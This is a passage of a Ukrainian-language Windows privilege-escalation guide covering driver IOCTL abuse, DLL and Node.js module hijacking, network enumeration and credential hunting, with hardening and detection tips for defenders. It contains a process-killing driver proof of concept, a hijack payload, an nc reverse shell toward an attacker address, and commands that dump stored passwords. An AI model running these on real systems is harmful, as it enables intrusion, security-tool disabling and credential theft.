Деякі підписані драйвери сторонніх виробників створюють об’єкт пристрою з надійним SDDL за допомогою IoCreateDeviceSecure, але забувають установити FILE_DEVICE_SECURE_OPEN у DeviceCharacteristics. Без цього прапорця захищений DACL не застосовується, коли пристрій відкривають через шлях із додатковим компонентом. Це дає змогу будь-якому непривілейованому користувачеві отримати дескриптор, використавши шлях простору імен на кшталт:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\aщось
- \\ .\\amsdk\\anyfile (з реального випадку)

Отримавши змогу відкрити пристрій, користувач може зловживати привілейованими IOCTL, які надає драйвер, для підвищення привілеїв (LPE) і втручання в роботу системи. Приклади можливостей, виявлених у реальних випадках:
- Повернення дескрипторів із повним доступом до довільних процесів (викрадення токенів / запуск оболонки SYSTEM через DuplicateTokenEx/CreateProcessAsUser).
- Необмежене читання/запис необроблених даних диска (втручання в автономному режимі, хитрощі для закріплення під час завантаження).
- Завершення довільних процесів, зокрема Protected Process/Light (PP/PPL), що дає змогу знищувати AV/EDR із користувацького режиму через ядро.

Мінімальний шаблон PoC (користувацький режим):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

Заходи захисту для розробників
- Завжди встановлюйте FILE_DEVICE_SECURE_OPEN під час створення об’єктів пристроїв, доступ до яких має обмежуватися DACL.
- Перевіряйте контекст виклику для привілейованих операцій. Додавайте перевірки PP/PPL, перш ніж дозволяти завершення процесів або повертати дескриптори.
- Обмежуйте IOCTL (маски доступу, METHOD_*, перевірка вхідних даних) і розгляньте моделі з брокером замість прямих привілеїв ядра.

Ідеї для виявлення загроз
- Відстежуйте відкриття з користувацького режиму підозрілих імен пристроїв (наприклад, \\ .\\amsdk*) і конкретні послідовності IOCTL, що вказують на зловживання.
- Застосовуйте список заблокованих уразливих драйверів Microsoft (HVCI/WDAC/Smart App Control) і ведіть власні списки дозволених/заборонених компонентів.


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>Перехоплення DLL через PATH

Якщо у вас є **права на запис у папці, що міститься в PATH** , ви можете перехопити DLL, яку завантажує процес, і **підвищити привілеї**.<sup>[[2]](#references)</sup>

Перевірте дозволи для всіх папок у PATH:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Докладніше про зловживання цією перевіркою:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>Перехоплення розв’язання модулів Node.js / Electron через `C:\node_modules`

Це різновид **неконтрольованого пошуку шляхів у Windows** , який впливає на програми **Node.js** і **Electron** , коли вони виконують імпорт без зазначення шляху, як-от `require("foo")`, а очікуваний модуль **відсутній**.<sup>[[20]](#references)</sup>

Node шукає пакети, рухаючись угору деревом каталогів і перевіряючи папки `node_modules` у кожному батьківському каталозі. У Windows цей пошук може дійти до кореня диска, тож програма, запущена з `C:\Users\Administrator\project\app.js`, може зрештою перевіряти:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

Якщо **користувач із низькими привілеями** може створити `C:\node_modules`, він може розмістити там шкідливий файл `foo.js` (або папку пакета) і чекати, поки **процес Node/Electron із вищими привілеями** спробує знайти відсутню залежність. Шкідливий код виконується в контексті безпеки процесу-жертви, тому це стає **підвищенням привілеїв до рівня локального адміністратора (LPE)** , якщо ціль працює від імені адміністратора, у межах запланованого завдання з підвищеними привілеями чи обгортки служби або в автоматично запущеній привілейованій настільній програмі.

Це особливо поширено, коли:

- залежність оголошена в `optionalDependencies`<sup>[[22]](#references)</sup>
- стороння бібліотека обгортає `require("foo")` у `try/catch` і продовжує роботу в разі помилки
- пакет видалили з виробничих збірок, не включили під час пакування або не вдалося встановити
- вразливий виклик `require()` міститься глибоко в дереві залежностей, а не в коді основної програми

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>Пошук вразливих цілей

Скористайтеся **Procmon** , щоб підтвердити шлях розв’язання:<sup>[[23]](#references)</sup>

- Відфільтруйте за `Process Name` = виконуваний файл цільової програми (`node.exe`, EXE-файл програми Electron або процес-обгортка)
- Відфільтруйте за `Path` `contains` `node_modules`
- Зверніть увагу на `NAME NOT FOUND` і останнє успішне відкриття файлу в `C:\node_modules`

Корисні шаблони для перевірки коду в розпакованих файлах `.asar` або вихідному коді програми:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>Експлуатація

1. Визначте **назву відсутнього пакета** за допомогою Procmon або під час перевірки коду.
2. Створіть кореневий каталог пошуку, якщо його ще немає:

```powershell
mkdir C:\node_modules
```

3. Розмістіть модуль із точно очікуваною назвою:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. Запустіть програму-жертву. Якщо програма намагається виконати `require("foo")`, а легітимний модуль відсутній, Node може завантажити `C:\node_modules\foo.js`.

Реальні приклади відсутніх необов’язкових модулів, які відповідають цьому шаблону, — `bluebird` і `utf-8-validate`, але саме **техніка** має ширше застосування: знайдіть будь-який **відсутній імпорт без зазначення шляху** , який розв’язуватиме привілейований процес Node/Electron у Windows.

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>Ідеї щодо виявлення та посилення захисту

- Створіть сповіщення, коли користувач створює `C:\node_modules` або записує туди нові файли чи пакети `.js`.
- Шукайте процеси з високим рівнем цілісності, які читають із `C:\node_modules\*`.
- Уключайте всі залежності середовища виконання у виробниче середовище та перевіряйте використання `optionalDependencies`.
- Перевіряйте сторонній код на наявність шаблонів безшумного перехоплення помилок `try { require("...") } catch {}`.
- Вимикайте необов’язкові перевірки, якщо бібліотека це підтримує (наприклад, у деяких конфігураціях `ws` можна уникнути перевірки застарілого `utf-8-validate` за допомогою `WS_NO_UTF_8_VALIDATE=1`).

## <span class="translation-source-anchor" id="network"></span>Мережа

### <span class="translation-source-anchor" id="shares"></span>Спільні ресурси

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>Файл hosts

Перевірте, чи немає у файлі hosts інших відомих комп’ютерів, прописаних вручну.

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>Мережеві інтерфейси й DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>Відкриті порти

Перевірте ззовні наявність **обмежених служб** .

```bash
netstat -ano #Opened ports?
```

Для локального процесу, що прослуховує порт, зіставте його PID із власником процесу, шляхом до виконуваного файла та будь-якою службою чи запланованим завданням, яке його запускає. Служба віддаленого керування може надати доступ від імені свого користувача робочого столу лише за умови, що це дозволяють автентифікація та засоби керування командами. Окремо перевірте користувацьку TCP-програму, що працює з обліковим записом із вищими привілеями: процес, що прослуховує порт, і шлях до двійкового файла — це лише пасивні підказки, тоді як автентифікований шлях через пошкодження пам’яті потребує аналізу саме цього двійкового файла та доступних для нього вхідних даних. Якщо здається, що відкритий порт належить системному процесу, перш ніж визначати серверну службу, зіставте його з [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface); саме лише правило переадресації не доводить, що адресат доступний або вразливий.

### <span class="translation-source-anchor" id="routing-table"></span>Таблиця маршрутизації

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>Таблиця ARP

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>Правила брандмауера

[**Перегляньте цю сторінку, щоб дізнатися про команди, пов’язані з брандмауером**](../basic-cmd-for-pentesters.md#firewall) **(перегляд правил, створення правил, вимкнення, вимкнення...)**

Більше[ команд для перерахування мережі — тут](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Підсистема Windows для Linux (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

Двійковий файл `bash.exe` також можна знайти в `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`

Якщо ви отримали права користувача root, можна прослуховувати будь-який порт (під час першого використання `nc.exe` для прослуховування порту через графічний інтерфейс з’явиться запит, чи дозволити `nc` роботу через брандмауер).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

Щоб легко запустити bash від імені root, можна спробувати `--default-user root`

Переглянути файлову систему `WSL` можна в папці `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\`

Наявність прав `root` у Linux усередині WSL сама собою не надає прав адміністратора Windows. Якщо поточний обліковий запис Windows має доступ до файлової системи дистрибутива, перегляньте файли історії команд оболонки (зокрема `/root/.bash_history`) на наявність команд, у яких могли зберегтися облікові дані; для підвищення привілеїв усе одно потрібен дійсний обліковий запис із вищими привілеями та дозволений спосіб автентифікації. Структура `LocalState\rootfs` характерна для старіших інсталяцій WSL; у WSL 2 дистрибутив зазвичай зберігається на віртуальному диску [`ext4.vhdx`](https://learn.microsoft.com/en-us/windows/wsl/disk-space), тому спершу визначте фактичний дистрибутив і шлях до його сховища. Не виводьте вміст історії команд під час автоматизованого переліку.

## <span class="translation-source-anchor" id="windows-credentials"></span>Облікові дані Windows

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Облікові дані Winlogon

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

Розглядайте `DefaultUserName` і `DefaultDomainName` як контекст облікового запису, а не облікові дані. Непорожнє значення `DefaultPassword` або `AltDefaultPassword` є знахідкою незашифрованого пароля в реєстрі. Якщо `AutoAdminLogon=1`, але незашифрований пароль недоступний для читання, це лише зачіпка: [Sysinternals Autologon може зберігати пароль як секрет LSA](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon), а звичайне читання реєстру не дає змоги встановити, чи існує цей секрет і чи можна його отримати. Перш ніж повідомляти про розкриття облікових даних, перевірте права доступу та фактичну конфігурацію входу.

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>Диспетчер облікових даних / сховище Windows

З [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
Сховище Windows зберігає облікові дані для серверів, вебсайтів та інших програм, які **Windows** може використовувати, щоб **автоматично входити в облікові записи користувачів**. Спершу може здатися, що користувачі можуть зберігати облікові дані для таких сайтів, як Facebook, Twitter або Gmail, і налаштувати браузери на автоматичний вхід, але це працює не так.

Сховище Windows зберігає облікові дані, які Windows може використовувати для автоматичного входу користувачів, тобто будь-яка **програма Windows, якій для доступу до ресурсу потрібні облікові дані** (сервера або вебсайту), **може використовувати цей Диспетчер облікових даних** і сховище Windows та застосовувати надані облікові дані, щоб користувачам не доводилося щоразу вводити ім’я користувача й пароль.

Якщо програми не взаємодіють із Диспетчером облікових даних, гадаю, вони не можуть використовувати облікові дані для певного ресурсу. Отже, якщо ваша програма хоче використовувати сховище, їй слід у якийсь спосіб **зв’язатися з Диспетчером облікових даних і запросити облікові дані для цього ресурсу** зі сховища за замовчуванням.

Скористайтеся командою `cmdkey`, щоб переглянути збережені на комп’ютері облікові дані.

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

Потім можна скористатися `runas` із параметрами `/savecred`, щоб застосувати збережені облікові дані. У наведеному нижче прикладі віддалений виконуваний файл запускається зі спільного ресурсу SMB.

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

Використання `runas` із наданим набором облікових даних.

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

Зверніть увагу: mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html), або модуль [Empire Powershells module](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1).

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>UWP PasswordVault / сховище облікових даних

Сучасні програми Windows UWP, Microsoft Edge і сучасні системні служби зберігають токени автентифікації та паролі у відкритому тексті в `PasswordVault` платформи універсальних програм Windows (UWP) (також доступному як `Web Credentials` у `vaultcmd`). Це сховище ізольоване в межах сеансу, і його можна розшифрувати вбудованими засобами без прав адміністратора чи `SeDebugPrivilege`.

Виконайте цю команду PowerShell у активному сеансі користувача, щоб миттєво отримати й розшифрувати всі збережені імена користувачів і паролі у відкритому тексті:

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

**API захисту даних (DPAPI)** забезпечує метод симетричного шифрування даних і переважно використовується в операційній системі Windows для симетричного шифрування асиметричних закритих ключів. Для підвищення ентропії під час шифрування використовується секрет користувача або системи.

**DPAPI дає змогу шифрувати ключі за допомогою симетричного ключа, похідного від даних для входу користувача**. У сценаріях із системним шифруванням використовуються секрети доменної автентифікації системи.

Зашифровані ключі RSA користувача, захищені за допомогою DPAPI, зберігаються в каталозі `%APPDATA%\Microsoft\Protect\{SID}`, де `{SID}` — це [ідентифікатор безпеки](https://en.wikipedia.org/wiki/Security_Identifier) користувача. **Ключ DPAPI, розташований поруч із головним ключем, який захищає закриті ключі користувача в тому самому файлі**, зазвичай складається з 64 байтів випадкових даних. (Важливо зазначити, що доступ до цього каталогу обмежений, тому переглянути його вміст за допомогою команди `dir` у CMD не можна, хоча це можна зробити через PowerShell).

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

Щоб розшифрувати його, можна скористатися **модулем mimikatz** `dpapi::masterkey` з відповідними аргументами (`/pvk` або `/rpc`).

**Файли облікових даних, захищені головним паролем** , зазвичай розташовані тут:

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

Щоб розшифрувати їх, можна скористатися **модулем mimikatz** `dpapi::cred` із відповідним параметром `/masterkey`.\
За допомогою модуля `sekurlsa::dpapi` можна **витягти багато головних** **ключів DPAPI** з **пам’яті** (якщо ви маєте права root).


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>Облікові дані PowerShell

**Облікові дані PowerShell** часто використовуються для **створення сценаріїв** та автоматизації, оскільки дають змогу зручно зберігати зашифровані облікові дані. Вони захищені за допомогою **DPAPI**, а це зазвичай означає, що розшифрувати їх може лише той самий користувач на тому самому комп’ютері, на якому їх було створено.

Експортований файл облікових даних може мати довільне ім’я або шлях із розширенням `.xml`. Якщо сценарій або інвентаризація файлів вказує на такий файл, визначте фактичний каталог профілю облікового запису, а не припускайте, що це `C:\Users`: [Windows може зберігати профілі в іншому місці](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory). Файл, який можна прочитати, — лише зачіпка; [у Windows команда `Export-Clixml` прив’язує зашифровані облікові дані до користувача й комп’ютера, що виконали експорт](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml), а будь-який відновлений обліковий запис має окремо мати належні права доступу до потрібної служби. Спершу перевірте шляхи й списки керування доступом (ACL), не виводячи зашифровані чи відкриті значення під час звичайного переліку.

Щоб **розшифрувати** облікові дані PowerShell із файлу, у якому вони містяться, можна виконати:

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>Wi-Fi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>Збережені підключення RDP

Їх можна знайти на `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
 і в `HKCU\Software\Microsoft\Terminal Server Client\Servers\`

### <span class="translation-source-anchor" id="recently-run-commands"></span>Нещодавно виконані команди

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**Диспетчер облікових даних віддаленого робочого стола**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

Використовуйте модуль `dpapi::rdg` **Mimikatz** із відповідним параметром `/masterkey`, щоб **розшифрувати будь-які файли .rdg**\
За допомогою модуля `sekurlsa::dpapi` Mimikatz можна **витягти з пам’яті багато головних ключів DPAPI**

**mRemoteNG використовує інше сховище підключень.** Перевірте XML-файли, доступні для читання, у `%APPDATA%\mRemoteNG` і в папці «Документи» користувача, зокрема файли зі звичайними назвами, як-от `config.xml`. Перш ніж вважати XML-файл потенційним джерелом облікових даних, визначте схему підключень і зашифровані атрибути `Password`. Збережене значення — це не пароль DPAPI/RDCMan; можливість його відновлення залежить від параметрів шифрування файлу та від того, чи використовувався власний головний пароль. Під час широкого перебирання не виводьте зашифровані значення.

**Експортовані профілі Remote Desktop Plus** також можуть бути доступні для читання в каталогах користувача або спільній папці адміністрування. У застарілому експорті `profiles.xml` є записи `Data/Profile` з елементами `ProfileName`, `Password` і `Secure`. Вважайте непорожній елемент пароля потенційним джерелом облікових даних, але не виводьте його й не припускайте, що він містить відкритий текст: [зауваження виробника](https://www.donkz.nl/) вказують, що захист профілю може бути прив’язаний до облікового запису й комп’ютера, на яких його створено, або налаштований менш суворо. Перш ніж покладатися на цей файл, перевірте його походження та умови відновлення.

### <span class="translation-source-anchor" id="sticky-notes"></span>Наліпки

Користувачі часто застосовують програму «Наліпки» на робочих станціях Windows, щоб **зберігати паролі** та іншу інформацію, не усвідомлюючи, що це файл бази даних. Цей файл розташований у `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` і його завжди варто пошукати та перевірити.

Іноді користувачі зберігають паролі та іншу інформацію в програмах для нотаток-наліпок. Пакетна програма Microsoft «Наліпки» зазвичай зберігає нотатки в `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`; старіші або інші програми можуть використовувати інші сховища профілю користувача, зокрема LevelDB. Перш ніж вважати відсутність файлу SQLite ознакою відсутності нотаток, визначте встановлену програму та формат сховища.

Якщо «Наліпки» використовують журналювання SQLite із випереджальним записом (WAL), окрема копія `plum.sqlite` може не містити нещодавно зафіксованих нотаток. Зберігайте відповідний файл `plum.sqlite-wal` разом із узгодженою копією бази даних, а також додайте `plum.sqlite-shm`, якщо він доступний; індекс спільної пам’яті можна відновити, але WAL є частиною постійного стану бази даних. Див. [документацію SQLite щодо WAL](https://www.sqlite.org/wal.html). Нотатка, що містить ім’я облікового запису або пароль, — це лише підказка щодо облікових даних: окремо перевірте обліковий запис, дозволений доступ і повторне використання пароля. Зашифрований запис у менеджері паролів додатково потребує фактичного ключа розшифрування та інтерпретації, специфічної для застосунку, перш ніж його можна буде вважати підтвердженням входу з вищими привілеями.

### AppCmd.exe

**Зверніть увагу: для відновлення паролів із AppCmd.exe потрібно мати права адміністратора та запускати програму з високим рівнем цілісності.**\
**AppCmd.exe** розташований у каталозі `%systemroot%\system32\inetsrv\`.\
Якщо цей файл існує, можливо, налаштовано деякі **облікові дані** , які можна **відновити**.

Цей код узято з [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1):

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

Перевірте, чи існує `C:\Windows\CCM\SCClient.exe`.\
Інсталятори **запускаються з привілеями SYSTEM**, багато з них вразливі до **DLL Sideloading (інформація з** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)).

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>Файли та реєстр (облікові дані)

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>Артефакти облікових даних у реєстрі інструментів підтримки

У деяких старих інсталяціях засобів віддаленої підтримки зберігаються назви значень, пов’язаних із паролями, у фіксованих розділах реєстру програм. Наприклад, за [поясненням постачальника щодо ключа реєстру](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988), `SecurityPasswordAES` у TeamViewer позначав налаштований статичний пароль сеансу у версіях до 9. Позначка в назві значення — лише підказка для перевірки: перш ніж оцінювати ці облікові дані, перевірте встановлену версію, доступність даних значення для читання, їхній формат і поточну поведінку автентифікації. Щоб перейти від пароля засобу віддаленої підтримки до облікового запису Windows із вищими привілеями, потрібно також фактично підтвердити повторне використання пароля та наявність дозволу на доступ до цього облікового запису. Не виводьте зашифровані дані та відновлені паролі під час звичайного переліку.

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>Спільні таблиці із захищеними аркушами

Якщо є підозра, що читабельна спільна книга містить дані облікових записів, розрізняйте **шифрування файлу** , захист аркуша та приховані стовпці. [Microsoft зазначає](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel), що захист аркуша обмежує редагування й не є засобом безпеки; сам по собі він не доводить, що вміст книги зашифровано. Переглядайте лише файли, доступ до яких дозволено та які стосуються справи, і не виводьте ймовірні секрети під час широкого переліку. Сам по собі шлях до читабельного файлу `.xlsx`, захищений аркуш або прихований стовпець не доводить, що в ньому є облікові дані чи що будь-який обліковий запис має вищі привілеї; окремо перевірте фактичні дані та поточні права облікового запису.

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>Збережені сервером CI патчі змін

Сервер CI може зберігати надіслані зміни вихідного коду у своєму каталозі даних навіть після завершення збірки. [У документації TeamCity зазначено](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html), що `system/changes` призначено для зберігання змін віддаленого запуску; каталог даних можна налаштувати, і він не обов’язково розташований у `ProgramData`. Читабельний патч може зберігати відомості про видалені або додані посилання на файл облікових даних, ключ шифрування чи скрипт, який використовує і те, й інше. Наприклад, для робочого процесу PowerShell `ConvertTo-SecureString -Key` потрібні і ключ AES, і зашифрований рядок; [у документації Microsoft зазначено](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring), що ключ передається окремо. Спершу переглядайте лише доступні назви патчів, а потім — відповідний вміст за наявності дозволу, не виводячи секрети під час звичайного переліку. Сам по собі шлях до патча, зашифроване значення або посилання на ключ не доводять наявності дійсних облікових даних чи доступу з вищими привілеями. Обмежуйте доступ за допомогою ACL до каталогів даних і не додавайте секрети до змін збірки.

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>Власна система ротації паролів локального адміністратора

Саморобний засіб ротації паролів може зберігати зашифрований пароль локального адміністратора в локальній службі, а облікові дані для сховища даних — у читабельному файлі `.env` або поруч із двійковим файлом засобу оновлення. Перевіряйте разом заплановане завдання засобу оновлення, обліковий запис, ACL конфігурації, слухач і дозволи сховища даних. Навіть до сховища даних, доступного лише через loopback-інтерфейс, може підключитися локальний користувач із дійсними обліковими даними, але сама автентифікація не доводить наявності дозволу на читання відповідних записів. Якщо початкове значення або матеріал ключа шифрування доступні поруч із шифротекстом, перш ніж покладатися на шифрування, перевірте точний спосіб виведення ключа. Схема, яка детерміновано виводить ключ AES із відкритого початкового значення за допомогою [`math/rand`](https://pkg.go.dev/math/rand) у Go, непридатна для захисту цього пароля; у документації Go зазначено, що цей пакет не призначений для випадкових даних, чутливих до безпеки. Перш ніж вважати відновлений пароль шляхом підвищення привілеїв, переконайтеся, що він актуальний і належить обліковому запису з групи локальних адміністраторів. Саме лише заплановане завдання, шлях до `.env` або зашифрований блок не доводять жодної з цих умов. Не виводьте паролі й матеріал ключів під час звичайного переліку.

